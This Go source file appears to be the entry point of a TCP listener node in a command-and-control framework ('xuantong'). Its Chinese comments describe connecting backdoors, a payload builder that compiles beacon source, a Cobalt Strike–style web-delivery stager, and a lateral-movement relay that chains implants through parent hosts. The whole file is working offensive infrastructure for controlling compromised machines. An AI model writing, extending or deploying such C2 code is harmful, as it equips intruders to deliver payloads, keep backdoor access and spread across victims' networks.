package main

import (
	"context"
	_ "embed"
	"log"
	"net"
	"os"
	"strings"

	"xuantong/sdk/listenerworker"
	"xuantong/sdk/workersdk"
)

// nodeName 是本节点的缺省名称。master 台账按 (kind, name) 幂等更新，同名重复添加
// 视为更新，所以部署时可用 --set name=... 改成现场需要的名字。
const nodeName = "xt-tcp-listener"

// versionFile 是本节点的自有版本号文件。
//
//go:embed VERSION
var versionFile string

// nodeVersion 返回本节点版本（如 "1.1.0"）。这是**节点自己的**版本，不是 SDK
// 的版本：master 按 spec 与自述能力判定，第三方节点（spec=tcp/v1）没有独立
// 版本就没法区分同一协议的不同小版本——台账里只能看到一个笼统的 "1.0.0"。
func nodeVersion() string {
	v := strings.TrimSpace(versionFile)
	if v == "" {
		return "0.0.0"
	}
	return v
}

// main 装配 TCP 监听器节点：
//
//	tcp.json（PSK / 数据面监听） + listener_sdk.json（接入密钥 / gRPC / 回连地址）
//	  → 主机台账 → XTLP/1 接入循环 → listenerworker.RunCLI（gRPC 控制面）
//
// 数据面在 gRPC 之前启动：端口占用这类错误应该在节点对外宣告「在线」之前暴露，
// 而不是让 master 添加成功后再发现后门连不上。
func main() {
	args := os.Args[1:]
	configPath := resolveConfigPath(args)
	sdkView, _ := readSDKConfig(configPath)
	listenFallback := sdkView.Listen
	if listenFallback == "" {
		// 首次运行（--init）时 SDK 配置还不存在，读不到 listen；这时从
		// `--set listen=...` 取，否则数据面会落到缺省端口，之后 tcp.json
		// 已经存在、优先级又高于 SDK 配置，运维设的端口就被无声忽略了。
		listenFallback = setValue(args, "listen")
	}
	if listenFallback == "" {
		listenFallback = defaultIngressListen
	}

	bizPath := businessConfigPath(configPath)
	biz, created, err := loadBusinessConfig(bizPath, listenFallback)
	if err != nil {
		log.Fatalf("装载数据面配置失败：%v", err)
	}
	if created {
		log.Printf("已生成数据面配置：%s（含新 PSK，权限 0600）", bizPath)
	}

	led := newLedger()
	publicHost := publicHostOf(sdkView.PublicAddr)
	svc := &service{led: led, sdkConfigPath: configPath, publicHost: publicHost}

	// 载荷编译器与 payload 下载服务（CS Scripted Web Delivery 风格）：
	//   - 编译器配置与横向链路共用 tcp.json 的 lateral.builder（Go 工具链 + beacon
	//     源码树）；横向链路关闭时两个能力互不拖累；
	//   - stager 是控制台命令 payload 的实现，不新增 RPC、不占能力清单项；
	//   - 对外地址缺省取 public_addr 的主机部分，取不到时回落到 lateral.public_host。
	builder := newPayloadBuilder(biz.Lateral.Builder, biz.PSK, strings.TrimSpace(sdkView.PublicAddr))
	stagerHost := publicHost
	if stagerHost == "" {
		stagerHost = strings.TrimSpace(biz.Lateral.PublicHost)
	}
	svc.builder = builder
	svc.stager = newStagerService(builder, stagerHost, log.Printf)

	// 横向链路：台账 + 中继端点 + 载荷编译器。
	//
	// 三者要么一起可用，要么一起不可用：lateral_v1 蕴含 builder_v1（叶子载荷
	// 必须由本节点编译），而中继端点是链路的入口。
	lateralOK := false
	if biz.Lateral.Enabled {
		lat, err := newLateralLedger(biz.Lateral)
		if err != nil {
			log.Fatalf("装载横向链路配置失败：%v", err)
		}
		svc.lateral = lat
		lateralOK = true
	}

	// --init / --regen-key 只生成配置就退出，不绑定端口。
	if !isInitOnly(args) {
		ingress, err := newIngressServer(led, biz)
		if err != nil {
			log.Fatalf("装配数据面接入失败：%v", err)
		}
		if err := ingress.start(); err != nil {
			log.Fatalf("%v", err)
		}
		defer func() { _ = ingress.close() }()
		svc.ingress = ingress
		log.Printf("数据面监听：%s（XTLP/1，PSK 已装载，白名单 %d 条，会话上限 %d）",
			ingress.addr(), len(biz.AllowFrom), biz.MaxConcurrent())

		if lateralOK {
			relay := newLateralRelay(led, svc.lateral, ingress, svc.publicHost)
			if err := relay.start(); err != nil {
				log.Fatalf("%v", err)
			}
			defer func() { _ = relay.close() }()
			svc.relay = relay
			// 叶子主机上线时按本地台账绑定链路，并让叶子的「出口 IP」取父级
			// 主机的出口 IP（parent/root/depth 由节点算，不采信后门自报）。
			wireLateralHooks(svc, ingress)
			log.Printf("横向中继监听：%s（xt-lateral/v1，随机路由已装载）", relay.addr())
			if svc.publicHost == "" && strings.TrimSpace(biz.Lateral.PublicHost) == "" {
				log.Printf("警告：没有可用的中继对外地址（public_addr 的主机部分为空），" +
					"父级后门将无法连上中继端点；请设置 tcp.json 的 lateral.public_host")
			}
		}
	}

	features := []string{
		workersdk.FeatureConsoleV1,
		workersdk.FeatureHostCommandV1,
		// Builder 常驻实现（载荷生成与横向链路开关解耦）：注入/克隆与
		// payload 生成不依赖 lateral_v1；工具链/源码树缺失时菜单返回
		// available=false + 原因，不阻断节点启动。
		workersdk.FeatureBuilderV1,
	}
	if lateralOK {
		features = append(features, workersdk.FeatureLateralV1)
	}

	opts := listenerworker.Options{
		Name:       nodeName,
		Version:    nodeVersion(),
		Protocol:   protocolID,
		Listen:     biz.Listen,
		PublicAddr: sdkView.PublicAddr,
		ExtraMeta: map[string]any{
			"transport": "tcp",
			"proto":     "xtlp/1",
			"port":      portOf(biz.Listen),
		},
		// 声明与实现必须一致：两者都实现了对应可选接口，SDK 启动期会校验。
		Features:   features,
		Capability: buildCapability(lateralOK),
		Stats: func() listenerworker.Stats {
			hosts, tasks := svc.stats()
			return listenerworker.Stats{HostCount: hosts, TaskCount: tasks}
		},
	}
	if lateralOK {
		opts.ExtraMeta["lateral"] = map[string]any{
			"protocol": "xt-lateral/v1",
			"relay":    svc.relayPort(),
			"route":    biz.Lateral.Route,
		}
	}

	// 横向能力按配置开关暴露：启用时用扩展类型（多实现 LateralProvider；
	// Builder 在基础类型上始终实现）。未启用时横向方法回 UNIMPLEMENTED，
	// master 侧按「节点未升级」降级，不给操作员一个必然失败的入口。
	var impl listenerworker.Service = svc
	if lateralOK {
		impl = &lateralService{service: svc}
	}

	if err := listenerworker.RunCLI(context.Background(), impl, opts); err != nil {
		log.Fatalln(err)
	}
}

// publicHostOf 从 public_addr（host:port）里取出主机部分。
//
// 中继端点的对外地址用它：父级后门要靠它连上中继端口。取不到时返回空串，
// 由部署方用 tcp.json 的 lateral.public_host 显式指定。
func publicHostOf(publicAddr string) string {
	host, _, err := net.SplitHostPort(strings.TrimSpace(publicAddr))
	if err != nil {
		return ""
	}
	return host
}
